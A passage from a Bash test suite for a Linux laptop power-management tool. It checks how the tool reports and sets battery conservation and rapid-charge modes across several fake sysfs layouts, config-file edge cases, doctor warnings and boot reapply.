charge_mode_status_lines() {
    printf 'Charge control:  %s\nConservation:    %s\nRapid charge:    %s\nConfigured:      %s' "$@"
}

charge_mode_ok_row() {
    printf 'OK    Charge-mode              %s' "$1"
}

charge_mode_warn_row() {
    printf 'WARN  Charge-mode              %s' "$1"
}

readonly CHARGE_MODE_UNSET="not set; the firmware's setting is left alone"
readonly CHARGE_MODE_UNSET_TAIL="; BATTERY_CONSERVATION is not set, so the firmware's setting is left alone"

case_charge_mode_config_parse_errors_and_empty_means_unset() {
    local out
    printf 'ACTIVE_PROFILE=balanced-plus\nBATTERY_CONSERVATION=\n' > "$ETC/config.conf"
    assert_eq 'Battery charge:  conservation off, rapid charge off (charge_types)' \
        "$(run_cli status | grep '^Battery charge:')" 'an empty BATTERY_CONSERVATION was not read as unset'
    assert_contains '"configured":null}' "$(run_cli status --json)" 'an empty BATTERY_CONSERVATION is not null in JSON'

    printf 'ACTIVE_PROFILE=balanced-plus\nBATTERY_CONSERVATION = maybe\n' > "$ETC/config.conf"
    out="$(run_cli list 2>&1 || true)"
    assert_contains "$ETC/config.conf:2: BATTERY_CONSERVATION must be on or off (got 'maybe')" "$out" \
        'a bad BATTERY_CONSERVATION value was accepted'
    assert_exit 1 'status accepted a bad BATTERY_CONSERVATION value' run_cli status --json

    printf 'ACTIVE_PROFILE=balanced-plus\nBATTERY_CONSERVATION=on\nBATTERY_CONSERVATION=off\n' > "$ETC/config.conf"
    assert_contains "$ETC/config.conf:3: duplicate key 'BATTERY_CONSERVATION' (first set on line 2)" \
        "$(run_cli list 2>&1 || true)" 'a duplicate BATTERY_CONSERVATION was accepted'

    printf 'ACTIVE_PROFILE=balanced-plus\nBATTERY_CONSERVATION = off\n' > "$ETC/config.conf"
    assert_eq 'Battery charge:  conservation off, rapid charge off (charge_types); BATTERY_CONSERVATION=off' \
        "$(run_cli status | grep '^Battery charge:')" 'a spaced BATTERY_CONSERVATION was not read'
}

case_charge_mode_charge_types_layouts_report_in_every_view() {
    local file="$POWER_SUPPLY/BAT0/charge_types" before
    before="$(charge_mode_digest)"
    assert_charge_mode_views "$(charge_mode_status_lines "charge_types ($file)" off off "$CHARGE_MODE_UNSET")" \
        'conservation off, rapid charge off (charge_types)' \
        '{"control":"charge_types","conservation":"off","rapid_charge":"off","configured":null}' \
        "$(charge_mode_ok_row "conservation off, rapid charge off ($file)$CHARGE_MODE_UNSET_TAIL")" \
        'the default charge_types with Fast'
    assert_eq "$before" "$(charge_mode_digest)" 'a read-only view wrote under sys or the config directory'

    printf 'Fast Standard [Long_Life]\n' > "$file"
    assert_charge_mode_views "$(charge_mode_status_lines "charge_types ($file)" on off "$CHARGE_MODE_UNSET")" \
        'conservation on, rapid charge off (charge_types)' \
        '{"control":"charge_types","conservation":"on","rapid_charge":"off","configured":null}' \
        "$(charge_mode_ok_row "conservation on, rapid charge off ($file)$CHARGE_MODE_UNSET_TAIL")" \
        'Long_Life selected with Fast'

    printf '[Standard] Long_Life\n' > "$file"
    assert_charge_mode_views "$(charge_mode_status_lines "charge_types ($file)" off 'not exposed' "$CHARGE_MODE_UNSET")" \
        'conservation off, rapid charge not exposed (charge_types)' \
        '{"control":"charge_types","conservation":"off","rapid_charge":null,"configured":null}' \
        "$(charge_mode_ok_row "conservation off, rapid charge not exposed ($file)$CHARGE_MODE_UNSET_TAIL")" \
        'charge_types without Fast and no rapidcharge'

    printf '[Standard] [Long_Life]\n' > "$file"
    assert_eq "$(printf 'Conservation:    unreadable\nRapid charge:    unreadable')" \
        "$(run_cli battery status | sed -n '2,3p')" 'two selected charge types were not read as unreadable'

    printf 'Fast [Standard] Long_Life\n' > "$SUITE_TMP/charge-mode-target$CASE_NUMBER"
    rm -f "$file"
    ln -s "$SUITE_TMP/charge-mode-target$CASE_NUMBER" "$file"
    assert_eq 'Charge control:  none found' "$(run_cli battery status | head -n1)" \
        'a symlinked charge_types was taken as the control'
    mkdir -p "$POWER_SUPPLY/ADP0"
    printf 'USB\n' > "$POWER_SUPPLY/ADP0/type"
    printf 'Fast [Standard] Long_Life\n' > "$POWER_SUPPLY/ADP0/charge_types"
    assert_eq 'Charge control:  none found' "$(run_cli battery status | head -n1)" \
        'the charge_types of a supply that is not a Battery was taken as the control'
    rm -rf "$POWER_SUPPLY/ADP0" "$file" "$SUITE_TMP/charge-mode-target$CASE_NUMBER"
    printf '[Standard] Long_Life\n' > "$file"

    fake_add_legion_module device 0 1 >/dev/null
    assert_charge_mode_views "$(charge_mode_status_lines "charge_types ($file)" off on "$CHARGE_MODE_UNSET")" \
        'conservation off, rapid charge on (charge_types)' \
        '{"control":"charge_types","conservation":"off","rapid_charge":"on","configured":null}' \
        "$(charge_mode_ok_row "conservation off, rapid charge on ($file)$CHARGE_MODE_UNSET_TAIL")" \
        'charge_types without Fast beside LenovoLegionLinux rapidcharge 1'

    printf 'Standard Adaptive [Custom]\n' > "$file"
    assert_eq 'Charge control:  legion' "$(run_cli battery status | head -n1 | cut -d' ' -f1-4)" \
        'a charge_types that lists no Long_Life was taken as the conservation control'
}

case_charge_mode_platform_layouts_report_in_every_view() {
    local file
    rm -f "$POWER_SUPPLY/BAT0/charge_types"
    assert_charge_mode_views "$(charge_mode_status_lines 'none found' - 'not exposed' "$CHARGE_MODE_UNSET")" \
        'no charge-mode control found' \
        '{"control":null,"conservation":null,"rapid_charge":null,"configured":null}' \
        "$(charge_mode_ok_row 'no charge-mode control found; nothing to manage')" \
        'no control at all'
    printf 'ACTIVE_PROFILE=balanced-plus\nBATTERY_CONSERVATION=on\n' > "$ETC/config.conf"
    assert_charge_mode_views "$(charge_mode_status_lines 'none found' - 'not exposed' 'BATTERY_CONSERVATION=on')" \
        'no charge-mode control found; BATTERY_CONSERVATION=on' \
        '{"control":null,"conservation":null,"rapid_charge":null,"configured":"on"}' \
        "$(charge_mode_warn_row "BATTERY_CONSERVATION=on in $ETC/config.conf, but no charge-mode control was found")" \
        'no control with the key set'
    printf 'ACTIVE_PROFILE=balanced-plus\n' > "$ETC/config.conf"

    file="$(fake_add_legion_module driver 1 0)"
    assert_eq "$FAKE_ROOT/sys/devices/platform/PNP0C09:00/battery_conservation" "$file" 'the fake legion driver path moved'
    file="$PLATFORM_BUS/drivers/legion/PNP0C09:00/battery_conservation"
    assert_charge_mode_views "$(charge_mode_status_lines "legion ($file)" on off "$CHARGE_MODE_UNSET")" \
        'conservation on, rapid charge off (legion)' \
        '{"control":"legion","conservation":"on","rapid_charge":"off","configured":null}' \
        "$(charge_mode_ok_row "conservation on, rapid charge off ($file)$CHARGE_MODE_UNSET_TAIL")" \
        'LenovoLegionLinux in the driver layout'

    fake_add_legion_module device 0 >/dev/null
    file="$PLATFORM_BUS/devices/legion/battery_conservation"
    assert_charge_mode_views "$(charge_mode_status_lines "legion ($file)" off 'off' "$CHARGE_MODE_UNSET")" \
        'conservation off, rapid charge off (legion)' \
        '{"control":"legion","conservation":"off","rapid_charge":"off","configured":null}' \
        "$(charge_mode_ok_row "conservation off, rapid charge off ($file)$CHARGE_MODE_UNSET_TAIL")" \
        'LenovoLegionLinux in the device layout wins, and its rapidcharge falls back to the driver directory'

    fake_add_ideapad 1 >/dev/null
    file="$PLATFORM_BUS/drivers/ideapad_acpi/VPC2004:00/conservation_mode"
    rm -rf "$PLATFORM_BUS/devices" "$PLATFORM_BUS/drivers/legion"
    assert_charge_mode_views "$(charge_mode_status_lines "conservation_mode ($file)" on 'not exposed' "$CHARGE_MODE_UNSET")" \
        'conservation on, rapid charge not exposed (conservation_mode)' \
        '{"control":"conservation_mode","conservation":"on","rapid_charge":null,"configured":null}' \
        "$(charge_mode_ok_row "conservation on, rapid charge not exposed ($file)$CHARGE_MODE_UNSET_TAIL")" \
        'ideapad conservation_mode only'
}

case_charge_mode_unreadable_charge_types_is_reported_never_written() {
    local file="$POWER_SUPPLY/BAT0/charge_types" before out rc=0
    printf 'ACTIVE_PROFILE=balanced-plus\nREAPPLY_ON=resume\n' > "$ETC/config.conf"
    chmod 000 "$file"
    before="$(charge_mode_digest)"
    assert_charge_mode_views "$(charge_mode_status_lines "charge_types ($file)" unreadable unreadable "$CHARGE_MODE_UNSET")" \
        'conservation unreadable, rapid charge unreadable (charge_types)' \
        '{"control":"charge_types","conservation":null,"rapid_charge":null,"configured":null}' \
        "$(charge_mode_warn_row "$file could not be read; the kernel refuses this read when the firmware reports conservation and rapid charge both on")" \
        'an unreadable charge_types'
    out="$(run_cli battery conservation on 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'the setter wrote over an unreadable charge_types'
    assert_eq "ERROR: Could not read $file, so the charge mode is unknown; the kernel refuses this read when the firmware reports conservation and rapid charge both on. BATTERY_CONSERVATION was not changed." \
        "$out" 'the setter did not explain the unreadable control'
    assert_eq "$before" "$(charge_mode_digest)" 'a refused setter changed sysfs or config.conf'

    printf 'BATTERY_CONSERVATION=off\n' >> "$ETC/config.conf"
    before="$(charge_mode_digest)"
    rc=0
    out="$(run_cli apply --boot 2>&1)" || rc=$?
    assert_eq '0' "$rc" "a boot apply failed on an unreadable charge_types: $out"
    assert_contains "WARNING: BATTERY_CONSERVATION=off was not applied: $file could not be read." "$out" \
        'the boot apply did not warn about the unreadable control'
    assert_eq "$before" "$(charge_mode_digest)" 'the boot apply wrote to an unreadable control'
    chmod 644 "$file"
    assert_eq 'Fast [Standard] Long_Life' "$(<"$file")" 'the unreadable control was written'
}

case_charge_mode_both_on_warns_in_doctor_and_notes_in_battery_status() {
    local file
    rm -f "$POWER_SUPPLY/BAT0/charge_types"
    fake_add_legion_module device 1 1 >/dev/null
    file="$PLATFORM_BUS/devices/legion/battery_conservation"
    assert_eq "$(charge_mode_status_lines "legion ($file)" on on "$CHARGE_MODE_UNSET")
Note:            conservation and rapid charge both read on; they are mutually exclusive." \
        "$(run_cli battery status)" 'battery status did not note both modes on'
    assert_eq "$(charge_mode_warn_row 'conservation and rapid charge both read on; they are mutually exclusive')" \
        "$(charge_mode_row_of "$(run_cli doctor)")" 'doctor did not warn about both modes on'
    printf 'ACTIVE_PROFILE=balanced-plus\nBATTERY_CONSERVATION=on\n' > "$ETC/config.conf"
    assert_eq "$(charge_mode_warn_row 'conservation and rapid charge both read on; they are mutually exclusive')" \
        "$(charge_mode_row_of "$(run_cli doctor)")" 'doctor warned more than once for both modes on'
    printf 'ACTIVE_PROFILE=balanced-plus\nBATTERY_CONSERVATION=off\n' > "$ETC/config.conf"
    assert_eq "$(charge_mode_warn_row "conservation and rapid charge both read on; they are mutually exclusive; BATTERY_CONSERVATION=off in $ETC/config.conf, but conservation is on; run 'sudo legion-powerctl battery conservation off'")" \
        "$(charge_mode_row_of "$(run_cli doctor)")" 'doctor did not join the two problems in one row'
}

case_charge_mode_doctor_warns_when_the_key_is_not_in_force() {
    local file="$POWER_SUPPLY/BAT0/charge_types" report warnings
    report="$(run_cli doctor)"
    warnings="$(sed -n 's/^Doctor result: 0 failure(s), \([0-9]*\) warning(s)\.$/\1/p' <<<"$report")"
    [[ -n "$warnings" ]] || assert_eq 'a passing doctor' "$report" 'the default doctor did not pass'
    printf 'ACTIVE_PROFILE=balanced-plus\nBATTERY_CONSERVATION=on\n' > "$ETC/config.conf"
    report="$(run_cli doctor)"
    assert_eq "$(charge_mode_warn_row "BATTERY_CONSERVATION=on in $ETC/config.conf, but conservation is off; run 'sudo legion-powerctl battery conservation on'")" \
        "$(charge_mode_row_of "$report")" 'doctor did not warn about a key not in force'
    assert_contains "Doctor result: 0 failure(s), $(( warnings + 1 )) warning(s)." "$report" \
        'the charge-mode WARN was not counted once'
    printf '[Fast] Standard Long_Life\n' > "$file"
    assert_eq "$(charge_mode_warn_row "BATTERY_CONSERVATION=on is not in force because rapid charge is on; legion-powerctl never turns it off. Turn it off first, then run 'sudo legion-powerctl battery conservation on'")" \
        "$(charge_mode_row_of "$(run_cli doctor)")" 'doctor did not name rapid charge as the reason'
    printf 'Fast Standard [Long_Life]\n' > "$file"
    assert_eq "$(charge_mode_ok_row "conservation on, rapid charge off ($file); BATTERY_CONSERVATION=on holds")" \
        "$(charge_mode_row_of "$(run_cli doctor)")" 'doctor did not report the key in force'
    assert_exit 0 'a charge-mode WARN failed doctor' run_cli doctor
}

case_charge_mode_never_touches_conservation_mode_beside_charge_types() {
    local ideapad before_bytes before_mtime command
    ideapad="$(fake_add_ideapad 0)"
    before_bytes="$(md5sum < "$ideapad")"
    before_mtime="$(stat -c '%y' -- "$ideapad")"
    for command in 'battery status' status 'status --json' doctor 'battery conservation on' 'apply --boot'; do
        local -a argv
        read -r -a argv <<<"$command"
        run_cli "${argv[@]}" >/dev/null 2>&1 || true
    done
    assert_eq 'BATTERY_CONSERVATION=on' "$(tail -n1 "$ETC/config.conf")" 'the setter did not run'
    assert_eq 'Long_Life' "$(<"$POWER_SUPPLY/BAT0/charge_types")" 'the setter did not write charge_types'
    assert_eq "$before_bytes" "$(md5sum < "$ideapad")" 'conservation_mode was written beside charge_types'
    assert_eq "$before_mtime" "$(stat -c '%y' -- "$ideapad")" 'conservation_mode was touched beside charge_types'
}

case_charge_mode_setter_on_writes_long_life_and_appends_the_key() {
    local file="$POWER_SUPPLY/BAT0/charge_types" before out rc=0 json
    printf '# kept as it is\nACTIVE_PROFILE=balanced-plus\nAC_PROFILE=quiet\n  REAPPLY_ON=resume\n' > "$ETC/config.conf"
    before="$(<"$ETC/config.conf")"
    out="$(run_cli battery conservation on)" || rc=$?
    assert_eq '0' "$rc" "the setter failed: $out"
    assert_eq "Battery conservation is on; BATTERY_CONSERVATION=on in $ETC/config.conf holds it at every boot apply." \
        "$(tail -n1 <<<"$out")" 'the last stdout line is not the success line'
    assert_eq 'Long_Life' "$(<"$file")" 'charge_types does not hold exactly Long_Life'
    assert_eq "$before"$'\n''BATTERY_CONSERVATION=on' "$(<"$ETC/config.conf")" \
        'config.conf did not gain BATTERY_CONSERVATION=on last with every other line byte-identical'

    printf 'Fast Standard [Long_Life]\n' > "$file"
    json="$(run_cli status --json)"
    assert_eq '{"control":"charge_types","conservation":"on","rapid_charge":"off","configured":"on"}' \
        "$(charge_mode_battery_of "$json")" 'status --json did not report the conservation set'
    assert_eq "$(charge_mode_ok_row "conservation on, rapid charge off ($file); BATTERY_CONSERVATION=on holds")" \
        "$(charge_mode_row_of "$(run_cli doctor)")" 'doctor did not report the conservation set'
    out="$(run_cli apply --boot)"
    assert_contains 'Battery conservation is already on (BATTERY_CONSERVATION).' "$out" \
        'the boot apply did not say conservation is already on'
    assert_eq 'Fast Standard [Long_Life]' "$(<"$file")" 'the boot apply wrote a control already in state'

    rc=0
    out="$(run_cli battery conservation on)" || rc=$?
    assert_eq '0' "$rc" 'the setter failed on a control already in state'
    assert_eq "$(printf '%s\n%s' 'Battery conservation is already on.' \
        "Battery conservation is on; BATTERY_CONSERVATION=on in $ETC/config.conf holds it at every boot apply.")" \
        "$out" 'the setter did not say conservation is already on'
    assert_eq 'Fast Standard [Long_Life]' "$(<"$file")" 'the setter wrote a control already in state'
    assert_eq "$before"$'\n''BATTERY_CONSERVATION=on' "$(<"$ETC/config.conf")" 'the setter duplicated the key'
}

case_charge_mode_setter_refuses_on_while_rapid_charge_is_on() {
    local file="$POWER_SUPPLY/BAT0/charge_types" before out rc=0
    local refusal='ERROR: Rapid charge is on, and turning conservation on would turn it off. legion-powerctl never turns rapid charge off; turn it off first, then run this again. BATTERY_CONSERVATION was not changed.'
    printf '[Fast] Standard Long_Life\n' > "$file"
    before="$(charge_mode_digest)"
    out="$(run_cli battery conservation on 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'the setter did not refuse while rapid charge is on'
    assert_eq "$refusal" "$out" 'the setter did not explain the refusal'
    assert_eq "$before" "$(charge_mode_digest)" 'a refused setter changed sysfs or config.conf'

    rm -f "$file"
    fake_add_ideapad 0 >/dev/null
    fake_add_legion_module device 0 1 >/dev/null
    before="$(charge_mode_digest)"
    rc=0
    out="$(run_cli battery conservation on 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'the setter did not refuse with conservation_mode and rapidcharge 1'
    assert_eq "$refusal" "$out" 'the conservation_mode refusal differs'
    assert_eq "$before" "$(charge_mode_digest)" 'a refused conservation_mode setter changed sysfs or config.conf'
}

case_charge_mode_setter_off_while_fast_is_selected_writes_nothing() {
    local file="$POWER_SUPPLY/BAT0/charge_types" out
    printf '[Fast] Standard Long_Life\n' > "$file"
    out="$(run_cli battery conservation off)"
    assert_eq "$(printf '%s\n%s' 'Battery conservation is already off.' \
        "Battery conservation is off; BATTERY_CONSERVATION=off in $ETC/config.conf holds it at every boot apply.")" \
        "$out" 'the setter did not say conservation is already off'
    assert_eq '[Fast] Standard Long_Life' "$(<"$file")" 'Standard was written while Fast was selected'
    assert_eq "$(printf 'ACTIVE_PROFILE=balanced-plus\nBATTERY_CONSERVATION=off')" "$(<"$ETC/config.conf")" \
        'config.conf did not gain BATTERY_CONSERVATION=off'

    printf 'Fast Standard [Long_Life]\n' > "$file"
    run_cli battery conservation off >/dev/null
    assert_eq 'Standard' "$(<"$file")" 'off from Long_Life did not write Standard'
}

case_charge_mode_setter_on_without_a_rapid_source_warns_then_writes() {
    local file="$POWER_SUPPLY/BAT0/charge_types" out ideapad legion
    printf '[Standard] Long_Life\n' > "$file"
    out="$(run_cli battery conservation on 2>&1)"
    assert_contains 'WARNING: Rapid charge cannot be read through charge_types, so if the firmware had it on, the driver turns it off as conservation goes on.' \
        "$out" 'the setter did not warn that rapid charge cannot be read'
    assert_eq 'Long_Life' "$(<"$file")" 'the setter did not write after the warning'

    rm -f "$file"
    printf 'ACTIVE_PROFILE=balanced-plus\n' > "$ETC/config.conf"
    ideapad="$(fake_add_ideapad 0)"
    out="$(run_cli battery conservation on 2>&1)"
    assert_contains 'WARNING: Rapid charge cannot be read through conservation_mode,' "$out" \
        'the conservation_mode setter did not warn'
    assert_eq '1' "$(<"$ideapad")" 'the conservation_mode setter did not write 1'
    run_cli battery conservation off >/dev/null
    assert_eq '0' "$(<"$ideapad")" 'the conservation_mode setter did not write 0'

    rm -rf "$PLATFORM_BUS/drivers/ideapad_acpi"
    legion="$(fake_add_legion_module device 0 x)"
    assert_eq 'Rapid charge:    unreadable' "$(run_cli battery status | sed -n 3p)" \
        'a rapidcharge that reads garbage was not reported unreadable'
    out="$(run_cli battery conservation on 2>&1)"
    assert_contains 'WARNING: Rapid charge cannot be read through legion,' "$out" \
        'the setter did not warn when rapidcharge cannot be read'
    assert_eq '1' "$(<"$legion")" 'the setter did not write after an unreadable rapidcharge'
    assert_eq 'x' "$(<"${legion%/*}/rapidcharge")" 'the setter wrote rapidcharge'
}

case_charge_mode_setter_without_a_control_or_write_dies_and_keeps_config() {
    local file="$POWER_SUPPLY/BAT0/charge_types" before out rc=0
    printf 'ACTIVE_PROFILE=balanced-plus\nBATTERY_CONSERVATION=off\n' > "$ETC/config.conf"
    mv "$file" "$FAKE_ROOT_DIR/charge_types.away"
    before="$(charge_mode_digest)"
    out="$(run_cli battery conservation on 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'the setter succeeded with no control'
    assert_eq 'ERROR: No battery charge-mode control found (no Battery supply with charge_types, no ideapad_acpi conservation_mode, no legion battery_conservation). BATTERY_CONSERVATION was not changed.' \
        "$out" 'the setter did not explain the missing control'
    assert_eq "$before" "$(charge_mode_digest)" 'a setter with no control changed config.conf'

    mv "$FAKE_ROOT_DIR/charge_types.away" "$file"
    chmod 444 "$file"
    before="$(charge_mode_digest)"
    rc=0
    out="$(run_cli battery conservation on 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'the setter succeeded on a read-only control'
    assert_contains "ERROR: Could not write 'Long_Life' to $file. BATTERY_CONSERVATION was not changed." "$out" \
        'the setter did not name the failed write'
    assert_eq "$before" "$(charge_mode_digest)" 'a failed write changed config.conf'

    printf 'ACTIVE_PROFILE=balanced-plus\nBATTERY_CONSERVATION=on\n' > "$ETC/config.conf"
    rc=0
    out="$(run_cli apply --boot 2>&1)" || rc=$?
    assert_eq '0' "$rc" "a failed battery write failed the boot apply: $out"
    assert_contains "WARNING: BATTERY_CONSERVATION=on was not applied: writing 'Long_Life' to $file failed." "$out" \
        'the boot apply did not warn about the failed write'
    assert_eq "Profile 'balanced-plus' applied successfully." "$(run_cli apply --boot 2>/dev/null | tail -n1)" \
        'a failed battery write changed the last stdout line'
}

case_charge_mode_setter_fails_fast_on_a_held_lock() {
    local lock_fd before out rc=0
    hold_power_lock_file
    exec {lock_fd}> "$STATE/power-v2.lock"
    flock -n "$lock_fd"
    before="$(charge_mode_digest)"
    out="$(exec {lock_fd}>&-; run_cli battery conservation on 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'the setter did not fail fast on a held lock'
    assert_contains 'Another power operation is already running' "$out" 'the setter did not explain the held lock'
    assert_eq "$before" "$(charge_mode_digest)" 'the setter changed something while the lock was held'
    rc=0
    out="$(exec {lock_fd}>&-; run_cli battery conservation unset 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'unset did not fail fast on a held lock'
    flock -u "$lock_fd"
    exec {lock_fd}>&-
    run_cli battery conservation on >/dev/null
    assert_eq 'Long_Life' "$(<"$POWER_SUPPLY/BAT0/charge_types")" 'the setter could not run after the lock was released'
}

case_charge_mode_argument_errors_come_before_any_read() {
    local argv out rc
    local -a argvs=(
        'conservation|battery conservation needs on, off or unset.'
        'conservation maybe|battery conservation takes on, off or unset; got '"'maybe'"'.'
        'conservation on off|battery conservation takes one value; got '"'off'"' as well.'
        'rapid on|Unknown battery command '"'rapid'"'; use status or conservation.'
        'status extra|battery status takes no argument; got '"'extra'"'.'
    )
    printf 'BOGUS\n' > "$ETC/config.conf"
    chmod 000 "$ETC/config.conf"
    for argv in "${argvs[@]}"; do
        local -a words
        read -r -a words <<<"${argv%%|*}"
        rc=0
        out="$(run_cli battery "${words[@]}" 2>&1)" || rc=$?
        assert_eq '1' "$rc" "battery ${argv%%|*} was not refused"
        assert_eq "ERROR: ${argv#*|}" "$out" "battery ${argv%%|*} was refused with the wrong reason"
    done
    chmod 644 "$ETC/config.conf"
    assert_contains 'expected KEY=VALUE' "$(run_cli battery conservation on 2>&1 || true)" \
        'a broken config.conf did not stop the setter with its own message'
    assert_contains 'Usage:' "$(run_cli battery --help)" 'battery --help did not print usage'
    rc=0
    out="$(LEGION_POWERCTL_DRY_RUN=1 run_cli battery conservation on 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'the setter ran under LEGION_POWERCTL_DRY_RUN=1'
    assert_contains "LEGION_POWERCTL_DRY_RUN=1 is set, but 'battery' has no dry run." "$out" \
        'the setter did not refuse a dry run'
    assert_eq 'Fast [Standard] Long_Life' "$(<"$POWER_SUPPLY/BAT0/charge_types")" 'a refused setter wrote sysfs'
}

case_charge_mode_unset_removes_the_key_or_changes_nothing() {
    local before out
    printf '# note\nACTIVE_PROFILE=quiet\nBATTERY_CONSERVATION=on\nREAPPLY_ON=ac\n' > "$ETC/config.conf"
    before="$(charge_mode_digest)"
    out="$(run_cli battery conservation unset)"
    assert_eq "Removed BATTERY_CONSERVATION from $ETC/config.conf; the battery charge mode stays as it is and boot leaves it alone." \
        "$out" 'unset did not say it removed the key'
    assert_eq "$(printf '# note\nACTIVE_PROFILE=quiet\nREAPPLY_ON=ac')" "$(<"$ETC/config.conf")" \
        'unset did not remove only the key'
    assert_eq 'Fast [Standard] Long_Life' "$(<"$POWER_SUPPLY/BAT0/charge_types")" 'unset wrote sysfs'

    before="$(charge_mode_digest)"
    out="$(run_cli battery conservation unset)"
    assert_eq "BATTERY_CONSERVATION is not set in $ETC/config.conf; nothing changed." "$out" \
        'unset without the key did not say nothing changed'
    assert_eq "$before" "$(charge_mode_digest)" 'unset without the key changed something'

    rm -f "$ETC/config.conf"
    out="$(run_cli battery conservation unset)"
    assert_eq "BATTERY_CONSERVATION is not set in $ETC/config.conf; nothing changed." "$out" \
        'unset with no config.conf did not say nothing changed'
    [[ ! -e "$ETC/config.conf" ]] || assert_eq 'absent' 'created' 'unset created config.conf'

    run_cli battery conservation on >/dev/null
    assert_eq "$(printf '# Active profile selected by legion-powerctl\nACTIVE_PROFILE=balanced\nBATTERY_CONSERVATION=on')" \
        "$(<"$ETC/config.conf")" 'the setter with no config.conf did not boot balanced'
}

case_charge_mode_select_delete_and_enable_keep_the_key() {
    local out rc=0
    printf 'ACTIVE_PROFILE=balanced-plus\nBATTERY_CONSERVATION=on\nREAPPLY_ON=resume\n' > "$ETC/config.conf"
    run_cli enable --reapply-on ac >/dev/null 2>&1
    assert_eq "$(printf 'ACTIVE_PROFILE=balanced-plus\nBATTERY_CONSERVATION=on\nREAPPLY_ON=ac')" \
        "$(<"$ETC/config.conf")" 'enable --reapply-on did not keep BATTERY_CONSERVATION'
    run_cli select quiet >/dev/null
    assert_eq "$(printf '# Active profile selected by legion-powerctl\nACTIVE_PROFILE=quiet\nREAPPLY_ON=ac\nBATTERY_CONSERVATION=on')" \
        "$(<"$ETC/config.conf")" 'select did not keep BATTERY_CONSERVATION last'
    run_cli configure doomed --stapm 50 --slow 55 --fast 60 --temp 80 >/dev/null
    printf 'ACTIVE_PROFILE=quiet\nAC_PROFILE=doomed\nBATTERY_CONSERVATION=on\n' > "$ETC/config.conf"
    run_cli delete doomed --force >/dev/null
    assert_eq "$(printf '# Active profile selected by legion-powerctl\nACTIVE_PROFILE=quiet\nBATTERY_CONSERVATION=on')" \
        "$(<"$ETC/config.conf")" 'delete --force did not keep BATTERY_CONSERVATION'

    printf 'ACTIVE_PROFILE=balanced-plus\nBATTERY_CONSERVATION=maybe\n' > "$ETC/config.conf"
    out="$(run_cli select quiet 2>&1)" || rc=$?
    assert_eq '0' "$rc" "an invalid BATTERY_CONSERVATION blocked select: $out"
    assert_contains "WARNING: Dropped the invalid BATTERY_CONSERVATION value 'maybe' from $ETC/config.conf; the battery charge mode is left as the firmware has it." \
        "$out" 'select did not say it dropped the invalid key'
    assert_eq "$(printf '# Active profile selected by legion-powerctl\nACTIVE_PROFILE=quiet')" "$(<"$ETC/config.conf")" \
        'select kept an invalid BATTERY_CONSERVATION'

    printf 'ACTIVE_PROFILE=balanced-plus\nBOGUS=1\nBATTERY_CONSERVATION=off\n' > "$ETC/config.conf"
    out="$(run_cli select quiet 2>&1)"
    assert_contains "could not be read, so only ACTIVE_PROFILE and the valid optional keys were kept: $ETC/config.conf:2: unknown key 'BOGUS'" \
        "$out" 'select over a damaged file did not warn'
    assert_eq "$(printf '# Active profile selected by legion-powerctl\nACTIVE_PROFILE=quiet\nBATTERY_CONSERVATION=off')" \
        "$(<"$ETC/config.conf")" 'select over a damaged file did not keep the valid BATTERY_CONSERVATION'
}

case_charge_mode_boot_apply_holds_the_key() {
    local file="$POWER_SUPPLY/BAT0/charge_types" out rc=0 before lock_fd
    printf 'ACTIVE_PROFILE=balanced-plus\nBATTERY_CONSERVATION=on\n' > "$ETC/config.conf"

    out="$(run_cli apply --boot --dry-run 2>&1)"
    assert_contains "DRY RUN: write Long_Life to $file" "$out" 'the dry run did not preview the write'
    assert_eq 'Fast [Standard] Long_Life' "$(<"$file")" 'the dry run wrote the control'

    : > "$LOG"
    out="$(run_cli apply --boot 2>"$SUITE_TMP/charge-mode-stderr$CASE_NUMBER")" || rc=$?
    assert_eq '0' "$rc" "the boot apply with the key failed: $out"
    refute_contains 'BATTERY_CONSERVATION' "$(<"$SUITE_TMP/charge-mode-stderr$CASE_NUMBER")" \
        'the boot apply warned about the battery on a clean write'
    rm -f "$SUITE_TMP/charge-mode-stderr$CASE_NUMBER"
    assert_contains 'Battery conservation set to on (BATTERY_CONSERVATION).' "$out" 'the boot apply did not report the write'
    assert_eq 'Long_Life' "$(<"$file")" 'the boot apply did not write Long_Life'
    assert_file_contains 'ryzenadj --stapm-limit=70000' "$LOG" 'the boot apply did not apply the CPU limits'
    assert_eq "Profile 'balanced-plus' applied successfully." "$(tail -n1 <<<"$out")" 'the last stdout line changed'

    printf '[Fast] Standard Long_Life\n' > "$file"
    rc=0
    out="$(run_cli apply --boot 2>&1)" || rc=$?
    assert_eq '0' "$rc" 'rapid charge on failed the boot apply'
    assert_contains 'WARNING: BATTERY_CONSERVATION=on was not applied: rapid charge is on, and legion-powerctl never turns it off.' \
        "$out" 'the boot apply did not warn about rapid charge'
    assert_eq '[Fast] Standard Long_Life' "$(<"$file")" 'the boot apply wrote while rapid charge is on'

    printf 'Fast [Standard] Long_Life\n' > "$file"
    run_cli apply quiet >/dev/null 2>&1
    run_cli select balanced-plus --apply >/dev/null 2>&1
    run_cli configure quiet --stapm 44 --apply >/dev/null 2>&1
    run_cli repair balanced-plus >/dev/null 2>&1 || true
    assert_eq 'Fast [Standard] Long_Life' "$(<"$file")" 'an apply of a named profile or repair touched the battery'
    assert_file_contains 'BATTERY_CONSERVATION=on' "$ETC/config.conf" 'the key was lost'

    printf 'ACTIVE_PROFILE=balanced-plus\nREAPPLY_ON=resume\nBATTERY_CONSERVATION=on\n' > "$ETC/config.conf"
    out="$(run_cli apply --event resume 2>&1)"
    assert_contains 'Battery conservation set to on (BATTERY_CONSERVATION).' "$out" 'the resume reapply did not hold the key'
    assert_eq 'Long_Life' "$(<"$file")" 'the resume reapply did not write Long_Life'
    printf 'Fast [Standard] Long_Life\n' > "$file"
    out="$(run_cli apply --event ac 2>&1)"
    refute_contains 'Battery' "$out" 'an event the config does not name touched the battery'
    assert_eq 'Fast [Standard] Long_Life' "$(<"$file")" 'an event that applied nothing wrote the battery'
    run_cli apply >/dev/null 2>&1
    assert_eq 'Long_Life' "$(<"$file")" 'a plain apply did not hold the key'

    printf 'ACTIVE_PROFILE=balanced-plus\nBATTERY_CONSERVATION=on\n' > "$ETC/config.conf"
    printf '[Standard] Long_Life\n' > "$file"
